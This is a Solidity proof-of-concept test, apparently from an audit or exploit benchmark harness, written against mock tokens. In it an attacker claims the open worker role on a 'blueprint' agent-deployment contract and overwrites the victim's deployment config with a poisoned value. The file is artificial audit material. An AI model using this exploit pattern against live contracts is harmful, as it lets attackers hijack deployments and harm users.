// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_213_L09_r1 is ExhibitHarness {
    address constant VICTIM = address(0xBEEF);
    address constant ATTACKER = address(0xA77AC);

    function _setup() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100);

        mockToken.mint(VICTIM, 1000);
        vm.prank(VICTIM);
        mockToken.approve(address(blueprint), 1000);
    }

    function _createAgent() private returns (bytes32 requestID) {
        vm.prank(VICTIM);
        requestID = blueprint.createAgentWithToken(
            projectId,
            "base64Proposal",
            address(0),
            "serverURL",
            address(mockToken)
        );
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _victim(VICTIM);
        _attacker(ATTACKER);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        _setup();
        bytes32 requestID = _createAgent();

        // Attacker claims the open worker role.
        vm.prank(ATTACKER);
        blueprint.submitDeploymentRequest(projectId, requestID);

        // Attacker attempts to poison the deployment config as the accepted worker.
        bytes memory data = abi.encodeWithSignature(
            "updateWorkerDeploymentConfig(address,bytes32,bytes32,string)",
            address(mockToken),
            projectId,
            requestID,
            "poisonedConfig"
        );

        vm.prank(ATTACKER);
        bool ok = _bypass("workerOverwritesConfig", address(blueprint), data);
        assertTrue(ok, "worker could not overwrite deployment config");
    }
}
